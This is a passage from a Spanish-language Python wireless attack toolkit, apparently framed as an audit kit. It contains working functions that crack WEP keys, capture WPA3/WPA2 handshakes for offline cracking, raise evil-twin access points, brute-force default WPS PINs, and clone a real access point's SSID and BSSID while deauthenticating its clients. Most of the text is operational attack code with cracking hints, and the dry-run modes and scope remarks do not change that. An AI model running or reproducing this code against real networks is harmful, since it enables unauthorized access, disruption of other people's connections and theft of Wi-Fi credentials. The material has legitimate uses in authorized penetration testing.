    bssid = validar_objetivo(interfaz, bssid, canal)
    if not 15 <= segundos <= 900:
        raise ValueError("--segundos debe estar entre 15 y 900")
    if seco:
        print(f"Plan: {segundos}s de IVs contra {bssid} (canal {canal}) y crack "
              "con aircrack-ng -a 1")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz en modo monitor")
    airodump, aircrack = binario("airodump-ng"), binario("aircrack-ng")
    os.umask(0o077)
    carpeta = _carpeta_capturas("wep_")
    cap = carpeta / "ivs"
    try:
        with open(os.devnull, "wb") as nada:
            captura = subprocess.Popen(
                [airodump, "--bssid", bssid, "-c", str(canal), "-w", str(cap),
                 interfaz], stdout=nada, stderr=nada, preexec_fn=limitar_captura)
            try:
                captura.wait(timeout=segundos)
            except subprocess.TimeoutExpired:
                captura.terminate()
                captura.wait(timeout=15)
        pcap = Path(str(cap) + "-01.cap")
        if not pcap.is_file():
            print("Captura WEP vacía: el AP no está en ese canal o no emite")
            return 3
        crack = subprocess.run([aircrack, "-a", "1", "-b", bssid, str(pcap)],
                               capture_output=True, text=True, timeout=120,
                               check=False)
        hallado = "KEY FOUND" in crack.stdout
        informe = carpeta / "aircrack.txt"
        informe.write_text(crack.stdout + crack.stderr, encoding="utf-8")
        if hallado:
            for linea in crack.stdout.splitlines():
                if "KEY FOUND" in linea:
                    partes = linea.split("[")
                    hexkey = partes[1].split("]")[0] if len(partes) > 1 else ""
                    print(f"Clave WEP hallada ({len(hexkey.replace(':', '')) // 2} "
                          f"bytes): ver {informe}")
                    break
        else:
            print("Sin clave WEP: faltan IVs (reintenta con más segundos o "
                  "genera tráfico con arpreplay)")
        return 0 if hallado else 1
    finally:
        _ceder(carpeta)


def wpa3(interfaz, bssid, canal, segundos=60, seco=False):
    """Captura marcos SAE/EAPOL (WPA3) con hcxdumptool y los convierte a 22000."""
    bssid = validar_objetivo(interfaz, bssid, canal)
    if not 10 <= segundos <= 600:
        raise ValueError("--segundos debe estar entre 10 y 600")
    if seco:
        print(f"Plan: {segundos}s de captura SAE/EAPOL de {bssid} (canal {canal}) "
              "con hcxdumptool y conversión a 22000")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz en modo monitor")
    hcx, conversion = binario("hcxdumptool"), binario("hcxpcapngtool")
    os.umask(0o077)
    carpeta = _carpeta_capturas("wpa3_")
    try:
        cap = carpeta / "sae.pcapng"
        bitacora = carpeta / "hcxdumptool.log"
        with open(os.devnull, "wb") as nada, bitacora.open("wb") as registro:
            subprocess.run(["timeout", "--signal=INT", "--kill-after=3s",
                            str(segundos), hcx, "-i", interfaz, "-c",
                            f"{canal}{'a' if canal <= 14 else 'b'}",
                            "-w", str(cap)], stdout=registro, stderr=nada,
                           check=False, preexec_fn=limitar_captura)
        sae = "sae" in bitacora.read_text(errors="replace").lower()
        hash_22000 = carpeta / "objetivo.22000"
        with open(os.devnull, "wb") as nada:
            subprocess.run([conversion, "-o", str(hash_22000), str(cap)],
                           stdout=nada, stderr=nada, timeout=60, check=False)
        lineas = (sum(1 for _ in hash_22000.open()) if hash_22000.is_file() else 0)
        print(f"SAE observado: {'sí' if sae else 'no'}; material 22000: {lineas} "
              f"hash(es); captura: {cap}")
        if lineas:
            print(f"ARTEFACTO={hash_22000}")
            print(f"Crackéalo con: auditor_generico.sh --tipo wifi {hash_22000}")
        return 0 if lineas else 1
    finally:
        _ceder(carpeta)


def _restaurar_si_monitor(interfaz):
    """Si la gestionada desaparecio porque airmon-ng la renombro a <X>mon
    (p. ej. tras un escaneo con «escanear» en mitad del menu), desactivar
    el monitor y devolver el nombre base. Sin esto, evil-twin/capture
    fallaban con «wlpX no tiene phy80211»."""
    if Path(f"/sys/class/net/{interfaz}").exists():
        return interfaz
    if Path(f"/sys/class/net/{interfaz}mon").exists():
        print(f"[i] {interfaz} no existe (monitor {interfaz}mon activo). "
              "Desactivando el monitor...")
        subprocess.run(["airmon-ng", "stop", f"{interfaz}mon"],
                       capture_output=True)
        for _ in range(15):
            if Path(f"/sys/class/net/{interfaz}").exists():
                break
            time.sleep(1)
        subprocess.run(["systemctl", "start", "NetworkManager"],
                       capture_output=True)
        subprocess.run(["nmcli", "device", "connect", interfaz],
                       capture_output=True)
        return interfaz
    raise ValueError(
        f"la interfaz {interfaz} no existe; si hay monitor activo "
        f"desactiva antes ({interfaz}mon) o responde otra interfaz")


def evil_twin(interfaz, ssid, canal=1, segundos=60, seco=False):
    """Clon abierto del SSID con hostapd+dnsmasq; cuenta qué clientes se asocian."""
    if not ssid or len(ssid) > 32:
        raise ValueError("--ssid debe tener 1-32 caracteres")
    if not 10 <= segundos <= 600:
        raise ValueError("--segundos debe estar entre 10 y 600")
    if seco:
        print(f"Plan: AP abierto '{ssid}' canal {canal} por {segundos}s en "
              f"{interfaz}; se perderá el WiFi durante la prueba y se contarán "
              "las asociaciones entrantes")
        return 0
    interfaz = _restaurar_si_monitor(interfaz)
    modo = _modo_interfaz(interfaz)
    if modo != "managed":
        raise ValueError(f"{interfaz} está en modo {modo}; evil-twin usa la "
                         "interfaz en managed (sin monitor)")
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    hostapd = binario("hostapd")
    dnsmasq = binario("dnsmasq")
    hostapd_cli = binario("hostapd_cli")
    carpeta = _carpeta_capturas("eviltwin_")
    conf = carpeta / "hostapd.conf"
    conf.write_text(
        f"interface={interfaz}\ndriver=nl80211\nssid={ssid}\n"
        f"hw_mode={'g' if canal <= 14 else 'a'}\nchannel={canal}\n"
        "ieee80211n=1\nwmm_enabled=0\n", encoding="utf-8")
    pids = []
    nmcli = shutil.which("nmcli") or shutil.which("nmcli", path="/usr/bin")
    try:
        with open(os.devnull, "wb") as nada:
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "off"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
        subprocess.run(["ip", "addr", "add", "192.168.250.1/24", "dev", interfaz],
                       check=False, capture_output=True, timeout=10)
        with open(os.devnull, "wb") as nada:
            subprocess.run([hostapd, "-B", "-P", str(carpeta / "hostapd.pid"),
                            str(conf)], stdout=nada, stderr=nada, timeout=30,
                           check=True)
            subprocess.run([dnsmasq, "-u", "root", "-i", interfaz,
                            "--pid-file=" + str(carpeta / "dnsmasq.pid"),
                            "--port=0", "--no-resolv",
                            f"--dhcp-range=192.168.250.50,192.168.250.150,12h",
                            "--dhcp-leasefile=" + str(carpeta / "dnsmasq.leases")],
                           stdout=nada, stderr=nada, timeout=30, check=True)
        time.sleep(segundos)
        asociados = set()
        estacion = subprocess.run(
            [hostapd_cli, "-i", interfaz, "-p", "/var/run/hostapd", "sta_first",
             interfaz], capture_output=True, text=True, timeout=10, check=False)
        actual = estacion.stdout.strip()
        while actual and actual.upper() != "FAIL" and len(asociados) < 64:
            asociados.add(actual)
            estacion = subprocess.run(
                [hostapd_cli, "-i", interfaz, "-p", "/var/run/hostapd",
                 "sta_next", f"{actual} {interfaz}"], capture_output=True,
                text=True, timeout=10, check=False)
            actual = estacion.stdout.strip()
        leases = (carpeta / "dnsmasq.leases")
        alquilados = (sum(1 for _ in leases.open()) if leases.is_file() else 0)
        for mac in sorted(asociados):
            print(f"asociado: {mac[:8]}xx:xx:xx:{mac[-5:]}")
        print(f"Dispositivos que se unieron al clon: {len(asociados)} "
              f"(DHCP concedido: {alquilados})")
        return 0 if asociados else 1
    finally:
        for nombre in ("hostapd.pid", "dnsmasq.pid"):
            archivo = carpeta / nombre
            if archivo.is_file():
                try:
                    os.kill(int(archivo.read_text().strip()), signal.SIGTERM)
                except (ProcessLookupError, ValueError):
                    pass
        subprocess.run(["ip", "addr", "del", "192.168.250.1/24", "dev", interfaz],
                       check=False, capture_output=True, timeout=10)
        with open(os.devnull, "wb") as nada:
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "on"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
        _ceder(carpeta)


def enterprise(interfaz, banda="abg", segundos=20, forzar=False, seco=False):
    """Detección de APs 802.1X (AUTH=MGT) y guía para eaphammer."""
    if seco:
        print(f"Plan: {segundos}s de escaneo y filtrado de APs con AUTH=MGT "
              f"(empresa) en banda {banda}")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz en modo monitor")
    airodump = binario("airodump-ng")
    os.umask(0o077)
    carpeta = _carpeta_capturas("mgt_")
    try:
        cap = carpeta / "barrido"
        with open(os.devnull, "wb") as nada:
            proceso = subprocess.Popen(
                [airodump, "-w", str(cap), "--output-format", "csv", "-a",
                 banda.upper(), interfaz], stdout=nada, stderr=nada,
                preexec_fn=limitar_captura)
            try:
                proceso.wait(timeout=segundos)
            except subprocess.TimeoutExpired:
                proceso.terminate()
                proceso.wait(timeout=15)
        csv = Path(str(cap) + "-01.csv")
        mgt = []
        if csv.is_file():
            for linea in csv.read_text(errors="replace").splitlines():
                campos = linea.split(",")
                if len(campos) > 13 and campos[0].count(":") == 5 \
                        and campos[7].strip() == "MGT":
                    mgt.append((campos[0], campos[3].strip(), campos[13].strip()))
        if mgt:
            for bssid, canal, essid in mgt:
                print(f"AP 802.1X: {bssid} canal {canal} ESSID '{essid.strip()}'")
            print("Ataque típico: eaphammer (hostapd-wpe + Evil Twin) para "
                  "capturar MSCHAPv2 y crackearlo con hashcat -m 5500")
            if not shutil.which("eaphammer"):
                print("eaphammer no está instalado: git clone https://github.com/"
                      "securestate/eaphammer && ./eaphammer --cert-wizard "
                      "(fuera del ámbito acotado del kit)")
            return 0
        print("Sin APs 802.1X (AUTH=MGT) en el barrido: el entorno es SOHO "
              "personal, el ataque enterprise no aplica")
        return 1
    finally:
        _ceder(carpeta)


def krack(seco=False):
    """Comprobación lado cliente: versiones de wpa_supplicant/hostapd vs KRACK y FragAttacks."""
    if seco:
        print("Plan: leer versiones locales de wpa_supplicant y hostapd y "
              "compararlas con los parches de KRACK (2.7) y FragAttacks (2.10)")
        return 0
    objetivos = {"wpa_supplicant": ("/usr/sbin/wpa_supplicant", "-v", "2.7",
                                    "KRACK (2017) se parcheó en 2.7"),
                 "hostapd": ("/usr/sbin/hostapd", "-v", "2.7",
                             "KRACK en el AP se parcheó en 2.7")}
    saneados = 0
    for nombre, (ruta, flag, minimo, nota) in objetivos.items():
        if not Path(ruta).exists():
            print(f"{nombre}: no instalado — no aplica")
            saneados += 1
            continue
        try:
            salida = subprocess.run([ruta, flag], capture_output=True, text=True,
                                    timeout=10, check=False)
            salida = salida.stdout + salida.stderr  # hostapd -v escribe por stderr
        except OSError:
            print(f"{nombre}: no se pudo ejecutar — inconcluso")
            continue
        version = ""
        for token in salida.replace("v", " ").split():
            if token[:1].isdigit() and "." in token:
                version = token
                break
        try:
            actual = tuple(int(x) for x in version.split(".")[:2])
            umbral = tuple(int(x) for x in minimo.split("."))
        except ValueError:
            print(f"{nombre}: versión ilegible — inconcluso")
            continue
        estado = "parcheado" if actual >= umbral else "VULNERABLE"
        print(f"{nombre} {version}: {estado} — {nota}")
        if actual >= umbral:
            saneados += 1
    print("FragAttacks (2021) exige además el kernel y el stack Bluetooth al día: "
          "mantén las actualizaciones de Debian; la prueba activa (client-attack "
          "de KRACK, demo_*.py de FragAttacks) ataca a los CLIENTES, no al AP, y "
          "queda fuera del ámbito acotado del kit")
    print("IMPORTANTE sobre el objetivo: KRACK se prueba CONTRA el supplicant "
          "del dispositivo que se conecta. Comprobarte a ti mismo solo dice si "
          "TU portátil está parcheado (y sí, lo estás: es el emisor y el "
          "receptor a la vez). Para una prueba activa hay que elegir OTRO "
          "objetivo: esta máquina emite un AP con hostapd (wifi-evil-twin) y "
          "el dispositivo elegido (un móvil o tablet antiguos sin parchear) se "
          "conecta a él; el parche que importa es el del cliente atacado, no "
          "el del emisor")
    return 0 if saneados == len(objetivos) else 1


def wps_pins(interfaz, bssid, canal, limite=10, seco=False):
    """Prueba los PINes WPS por defecto conocidos de fabricantes."""
    bssid = validar_objetivo(interfaz, bssid, canal)
    lista = Path(__file__).resolve().parent / "wordlists" / "wps_pins_fabricante.txt"
    if not lista.is_file():
        raise ValueError(f"falta {lista}")
    pines = [linea.strip() for linea in lista.read_text().splitlines()
             if linea.strip() and not linea.startswith("#")]
    limite = max(1, min(int(limite), len(pines)))
    if seco:
        print(f"Plan: hasta {limite} PINes por defecto ({len(pines)} en el "
              f"diccionario) contra {bssid}, canal {canal}")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz en modo monitor")
    reaver = binario("reaver")
    os.umask(0o077)
    carpeta = _carpeta_capturas("wpspins_")
    try:
        for indice, pin in enumerate(pines[:limite], 1):
            registro = open(carpeta / f"pin_{pin}.log", "w", encoding="utf-8")
            with registro:
                try:
                    proceso = subprocess.run(
                        [reaver, "-i", interfaz, "-b", bssid, "-c", str(canal),
                         "-p", pin, "-e", "-d", "5", "-vv", "-L"],
                        stdout=registro, stderr=subprocess.STDOUT, timeout=90,
                        check=False, cwd=carpeta, preexec_fn=limitar_log)
                except subprocess.TimeoutExpired:
                    proceso = None
            texto = (carpeta / f"pin_{pin}.log").read_text(errors="replace")
            if proceso is not None and ("PIN Verified" in texto
                                        or "WPS PIN: " in texto
                                        and "successful" in texto):
                print(f"PIN aceptado: {pin[:2]}**{pin[-2:]} (ver "
                      f"{carpeta / f'pin_{pin}.log'})")
                return 0
            print(f"pin {indice}/{limite}: {pin[:2]}**{pin[-2:]} rechazado")
        print("Ningún PIN por defecto del diccionario fue aceptado")
        return 1
    finally:
        _ceder(carpeta)



def _clientes_del_csv(csv_path, bssid):
    """MACs de estaciones asociadas a bssid según el CSV de airodump."""
    clientes = set()
    if not Path(csv_path).is_file():
        return clientes
    for linea in Path(csv_path).read_text(errors="replace").splitlines():
        campos = linea.split(",")
        if len(campos) > 6 and campos[0].count(":") == 5 \
                and campos[1].strip().upper() == bssid:
            clientes.add(campos[0])
    return clientes


def evil_capture(interfaz, ssid, bssid, canal, segundos=90, seco=False):
    """Evil twin capturamanos: clona ESSID+BSSID exactos con WPA2, desautentica
    a los clientes del AP real y captura sus handshakes de reintento."""
    if not ssid:
        raise ValueError("--ssid es obligatorio (el SSID a clonar)")
    if not 30 <= segundos <= 300:
        raise ValueError("--segundos debe estar entre 30 y 300")
    if seco:
        print(f"Plan: clonar '{ssid}' ({bssid}, canal {canal}) con WPA2-PSK "
              f"dummy en {interfaz}, desautenticar clientes y capturar "
              f"handshakes de reintento durante {segundos}s")
        return 0
    interfaz = _restaurar_si_monitor(interfaz)
    bssid = validar_objetivo(interfaz, bssid, canal)
    if os.geteuid() != 0:
        raise ValueError("requiere sudo; la interfaz debe estar en managed "
                         "(sin monitor) y con NetworkManager suelto")
    hostapd = binario("hostapd")
    airodump = binario("airodump-ng")
    aireplay = binario("aireplay-ng")
    conversion = binario("hcxpcapngtool")
    iw = binario("iw")
    phy = Path(f"/sys/class/net/{interfaz}/phy80211")
    if not phy.exists():
        raise ValueError(f"{interfaz} no tiene phy80211")
    phy = phy.readlink().name if hasattr(phy, "readlink") else os.readlink(phy).split("/")[-1]
    os.umask(0o077)
    carpeta = _carpeta_capturas("evilcap_")
    conf = carpeta / "hostapd.conf"
    conf.write_text(
        f"interface={interfaz}\ndriver=nl80211\nbssid={bssid}\n"
        f"ssid={ssid}\n"
        f"hw_mode={'g' if canal <= 14 else 'a'}\nchannel={canal}\n"
        "ieee80211n=1\nwmm_enabled=0\nauth_algs=1\nwpa=2\n"
        "wpa_passphrase=kit-audit-clone-sin-secreto\n"
        "wpa_key_mgmt=WPA-PSK\nwpa_pairwise=CCMP\nrsn_pairwise=CCMP\n",
        encoding="utf-8")
    vif = "kitcap"
    nmcli = shutil.which("nmcli") or shutil.which("nmcli", path="/usr/bin")
    mac_original = ""
    try:
        mac_original = Path(f"/sys/class/net/{interfaz}/address").read_text().strip()
        with open(os.devnull, "wb") as nada:
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "off"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
            time.sleep(2)  # NM necesita soltar el nl80211 antes de hostapd
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
            subprocess.run(["ip", "link", "set", interfaz, "address", bssid],
                           stdout=nada, stderr=nada, timeout=15, check=False)
        with (carpeta / "hostapd.err").open("w+") as errf:
            # stderr a fichero: con -B el daemon hereda la tubería y un pipe
            # de capture_output bloquearía o perdería el diagnóstico
            arranque = subprocess.run(
                [hostapd, "-B", "-P", str(carpeta / "hostapd.pid"), str(conf)],
                stdout=errf, stderr=errf, timeout=30, check=False)
            if arranque.returncode != 0:
                errf.seek(0)
                raise ValueError("hostapd no pudo levantar el clon: "
                                 + errf.read().strip()[-300:])
        with open(os.devnull, "wb") as nada:
            creacion = subprocess.run(
                [iw, "phy", phy, "interface", "add", vif, "type", "monitor"],
                stdout=nada, stderr=nada, timeout=15, check=False)
        if creacion.returncode != 0:
            raise ValueError("el chip no permite AP+monitor simultáneos "
                             "(iw interface add falló): en mt7925 prueba "
                             "otro canal o reinicia el driver mt7925e")
        with open(os.devnull, "wb") as nada:
            subprocess.run(["ip", "link", "set", vif, "up"], stdout=nada,
                           stderr=nada, timeout=10, check=False)
            subprocess.run([iw, "dev", vif, "set", "channel", str(canal)],
                           stdout=nada, stderr=nada, timeout=10, check=False)
        cap = carpeta / "reintentos"
        with open(os.devnull, "wb") as nada:
            cazador = subprocess.Popen(
                [airodump, "--bssid", bssid, "-c", str(canal), "-w", str(cap),
                 vif], stdout=nada, stderr=nada, preexec_fn=limitar_captura)
        try:
            time.sleep(12)  # ventana de descubrimiento: quien no esté
            # asociado y visible en el CSV no va a reconectarse nunca
            clientes = _clientes_del_csv(str(cap) + "-01.csv", bssid)
            if clientes:
                print(f"clientes asociados al AP real: {len(clientes)}: "
                      + ", ".join(sorted(clientes)))
            else:
                print("AVISO: 0 clientes asociados tras 12 s de airodump en "
                      "el canal: el deauth no capturará handshakes si nadie "
                      "estaba conectado. Conecta un dispositivo al SSID real "
                      "y repite la prueba")
            with open(os.devnull, "wb") as nada:
                if clientes:
                    # deauth dirigido por cliente: el broadcast lo traga el
                    # propio clon y a veces ni llega a los asociados
                    for cliente in sorted(clientes)[:8]:
                        subprocess.run(
                            [aireplay, "--deauth", "2", "-a", bssid,
                             "-c", cliente, vif, "--ignore-negative-one"],
                            stdout=nada, stderr=nada, timeout=45,
                            check=False)
                else:
                    subprocess.run(
                        [aireplay, "--deauth", "4", "-a", bssid, vif,
                         "--ignore-negative-one"], stdout=nada, stderr=nada,
                        timeout=45, check=False)
            time.sleep(max(10, segundos - 25))
        finally:
            cazador.terminate()
            cazador.wait(timeout=15)
        pcap = Path(str(cap) + "-01.cap")
        csv = Path(str(cap) + "-01.csv")
        clientes = _clientes_del_csv(csv, bssid)
        hash_22000 = carpeta / "reintentos.22000"
        lineas = 0
        if pcap.is_file():
            with open(os.devnull, "wb") as nada:
                subprocess.run([conversion, "-o", str(hash_22000), str(pcap)],
                               stdout=nada, stderr=nada, timeout=60,
                               check=False)
            if hash_22000.is_file():
                lineas = sum(1 for _ in hash_22000.open())
        print(f"clientes vistos del AP real: {len(clientes)}; "
              f"handshakes capturados: {lineas}")
        if lineas:
            print(f"ARTEFACTO={hash_22000}")
            print(f"Crackéalo con: auditor_generico.sh --tipo wifi {hash_22000}")
        else:
            print("Sin handshakes: los clientes no reintentaron contra el clon "
                  "(señal débil o PMF activo en el AP real)")
        return 0 if lineas else 1
    finally:
        pid = carpeta / "hostapd.pid"
        if pid.is_file():
            try:
                os.kill(int(pid.read_text().strip()), signal.SIGTERM)
            except (ProcessLookupError, ValueError):
                pass
        with open(os.devnull, "wb") as nada:
            subprocess.run([iw, "dev", vif, "del"], stdout=nada, stderr=nada,
                           timeout=10, check=False)
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
            if mac_original:
                for _ in range(3):  # hostapd puede tardar en soltar el bdev
                    suelta = subprocess.run(
                        ["ip", "link", "set", interfaz, "address",
                         mac_original], stdout=nada, stderr=nada,
                        timeout=15, check=False)
                    if suelta.returncode == 0:
                        break
                    time.sleep(2)
                    subprocess.run(["ip", "link", "set", interfaz, "down"],
                                   stdout=nada, stderr=nada, timeout=15,
                                   check=False)
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "on"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
        _ceder(carpeta)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    sub = parser.add_subparsers(dest="accion", required=True)
    for accion in ("wifi-wps-pin", "wifi-pmkid"):
        subparser = sub.add_parser(accion)
        subparser.add_argument("--interfaz", required=True)
        subparser.add_argument("--bssid", required=True)
        subparser.add_argument("--canal", type=int, required=True)
        subparser.add_argument("--dry-run", action="store_true")
        if accion == "wifi-wps-pin":
            subparser.add_argument("--limite-intentos", type=int, default=3)
            subparser.add_argument("--pixie", action="store_true",
                                   help="Pixie Dust: crack offline del PIN sin fuerza bruta")
        else:
            subparser.add_argument("--banda", choices=("2g", "5g"))
            subparser.add_argument("--segundos", type=int, default=30)
            subparser.add_argument("--salida")
    deauth_parser = sub.add_parser("wifi-deauth")
    deauth_parser.add_argument("--interfaz", required=True)
    deauth_parser.add_argument("--bssid", required=True)
    deauth_parser.add_argument("--cliente")
    deauth_parser.add_argument("--golpes", type=int, default=10)
    deauth_parser.add_argument("--dry-run", action="store_true")
    scan_parser = sub.add_parser("wifi-wps-scan")
    scan_parser.add_argument("--interfaz", required=True)
    scan_parser.add_argument("--canal", type=int)
    scan_parser.add_argument("--segundos", type=int, default=20)
    scan_parser.add_argument("--dry-run", action="store_true")
    escanear_parser = sub.add_parser("wifi-escanear")
    escanear_parser.add_argument("--guardar-en",
                                 help="ruta donde volcar la lista parcial "
                                      "cada 10 s y al interrumpir")
    escanear_parser.add_argument("--interfaz", required=True)
    escanear_parser.add_argument("--banda", choices=("bg", "a", "abg"), default="abg")
    escanear_parser.add_argument("--segundos", type=int, default=20)
    escanear_parser.add_argument("--forzar", action="store_true")
    escanear_parser.add_argument("--dry-run", action="store_true")
    wpsplinter_parser = sub.add_parser("wifi-wpsplinter")
    wpsplinter_parser.add_argument("--interfaz", required=True)
    wpsplinter_parser.add_argument("--ssid", required=True)
    wpsplinter_parser.add_argument("--salida")
    wpsplinter_parser.add_argument("--dry-run", action="store_true")
    wep_parser = sub.add_parser("wifi-wep")
    wep_parser.add_argument("--interfaz", required=True)
    wep_parser.add_argument("--bssid", required=True)
    wep_parser.add_argument("--canal", type=int, required=True)
    wep_parser.add_argument("--segundos", type=int, default=90)
    wep_parser.add_argument("--dry-run", action="store_true")
    wpa3_parser = sub.add_parser("wifi-wpa3")
    wpa3_parser.add_argument("--interfaz", required=True)
    wpa3_parser.add_argument("--bssid", required=True)
    wpa3_parser.add_argument("--canal", type=int, required=True)
    wpa3_parser.add_argument("--segundos", type=int, default=60)
    wpa3_parser.add_argument("--dry-run", action="store_true")
    twin_parser = sub.add_parser("wifi-evil-twin")
    twin_parser.add_argument("--interfaz", required=True)
    twin_parser.add_argument("--ssid", required=True)
    twin_parser.add_argument("--canal", type=int, default=1)
    twin_parser.add_argument("--segundos", type=int, default=60)
    twin_parser.add_argument("--dry-run", action="store_true")
    mgt_parser = sub.add_parser("wifi-enterprise")
    mgt_parser.add_argument("--interfaz", required=True)
    mgt_parser.add_argument("--banda", choices=("bg", "a", "abg"), default="abg")
    mgt_parser.add_argument("--segundos", type=int, default=20)
    mgt_parser.add_argument("--forzar", action="store_true")
    mgt_parser.add_argument("--dry-run", action="store_true")
    evilcap_parser = sub.add_parser("wifi-evil-capture")
    evilcap_parser.add_argument("--interfaz", required=True)
    evilcap_parser.add_argument("--ssid", required=True)
    evilcap_parser.add_argument("--bssid", required=True)
    evilcap_parser.add_argument("--canal", type=int, required=True)
    evilcap_parser.add_argument("--segundos", type=int, default=90)
    evilcap_parser.add_argument("--dry-run", action="store_true")
    krack_parser = sub.add_parser("wifi-krack")
    krack_parser.add_argument("--dry-run", action="store_true")
    pins_parser = sub.add_parser("wps-pins")
    pins_parser.add_argument("--interfaz", required=True)
    pins_parser.add_argument("--bssid", required=True)
    pins_parser.add_argument("--canal", type=int, required=True)
    pins_parser.add_argument("--limite-intentos", type=int, default=10)
    pins_parser.add_argument("--dry-run", action="store_true")
    monitor_parser = sub.add_parser("wifi-monitor")
    monitor_parser.add_argument("--interfaz")
    monitor_parser.add_argument("--accion", dest="accion_monitor",
                                choices=("activar", "desactivar"))
    monitor_parser.add_argument("--listar", action="store_true")
    monitor_parser.add_argument("--forzar", action="store_true")
    monitor_parser.add_argument("--dry-run", action="store_true")
    reset_parser = sub.add_parser("wifi-reset")
    reset_parser.add_argument("--interfaz")
    reset_parser.add_argument("--con-driver", action="store_true",
                              help="además del down/up, rebind completo del "
                                   "driver PCI (tarjeta colgada)")
    reset_parser.add_argument("--dry-run", action="store_true")
    connect_parser = sub.add_parser("wifi-conectar")
    connect_parser.add_argument("--ssid", required=True)
    connect_parser.add_argument("--pass", dest="clave",
                                help="sin eco en terminal si se omite")
    connect_parser.add_argument("--interfaz")
    connect_parser.add_argument("--script",
                                help="ruta del guion .sh de reconexión "
                                     "(por defecto ~/wifi-<ssid>.sh)")
    connect_parser.add_argument("--espera", type=int, default=25)
    connect_parser.add_argument("--dry-run", action="store_true")
    mac_parser = sub.add_parser("wifi-mac")
    mac_parser.add_argument("--interfaz")
    mac_parser.add_argument("--mac", help="AA:BB:CC:DD:EE:FF o 'random'")
    mac_parser.add_argument("--restaurar", action="store_true",
                            help="devolver la MAC permanente de fábrica")
    mac_parser.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()
    try:
        if args.accion == "wifi-wps-pin":
            return wps_pin(args.interfaz, args.bssid, args.canal,
                           args.limite_intentos, args.dry_run, args.pixie)
        if args.accion == "wifi-deauth":
            return deauth(args.interfaz, args.bssid, args.cliente,
                          args.golpes, args.dry_run)
        if args.accion == "wifi-wps-scan":
            return wps_scan(args.interfaz, args.canal, args.segundos, args.dry_run)
        if args.accion == "wifi-escanear":
            return wifi_escanear(args.interfaz, args.banda, args.segundos,
                                 args.forzar, args.dry_run, args.guardar_en)
        if args.accion == "wifi-wpsplinter":
            return wifi_wpsplinter(args.interfaz, args.ssid, args.salida, args.dry_run)
        if args.accion == "wifi-wep":
            return wep(args.interfaz, args.bssid, args.canal, args.segundos,
                       args.dry_run)
        if args.accion == "wifi-wpa3":
            return wpa3(args.interfaz, args.bssid, args.canal, args.segundos,
                        args.dry_run)
        if args.accion == "wifi-evil-twin":
            return evil_twin(args.interfaz, args.ssid, args.canal, args.segundos,
                             args.dry_run)
        if args.accion == "wifi-enterprise":
            return enterprise(args.interfaz, args.banda, args.segundos,
                              args.forzar, args.dry_run)
        if args.accion == "wifi-evil-capture":
            return evil_capture(args.interfaz, args.ssid, args.bssid,
                                args.canal, args.segundos, args.dry_run)
        if args.accion == "wifi-krack":
            return krack(args.dry_run)
        if args.accion == "wps-pins":
            return wps_pins(args.interfaz, args.bssid, args.canal,
                            args.limite_intentos, args.dry_run)
        if args.accion == "wifi-mac":
            return wifi_mac(args.interfaz, args.mac, args.restaurar,
                            args.dry_run)
        if args.accion == "wifi-conectar":
            return wifi_connect(args.ssid, args.clave, args.interfaz,
                                args.script, args.espera, args.dry_run)
        if args.accion == "wifi-reset":
            return wifi_reset(args.interfaz, args.con_driver, args.dry_run)
        if args.accion == "wifi-monitor":
            if args.listar:
                return listar_interfaces_wifi()
            if not args.interfaz or not args.accion_monitor:
                parser.error("wifi-monitor requiere --listar, o --interfaz y --accion")
            return wifi_monitor(args.interfaz, args.accion_monitor, args.forzar, args.dry_run)
        return pmkid(args.interfaz, args.bssid, args.canal, args.banda,
                     args.segundos, args.salida, args.dry_run)
    except (OSError, ValueError, subprocess.TimeoutExpired) as exc:
        parser.error(str(exc))


if __name__ == "__main__":
    raise SystemExit(main())
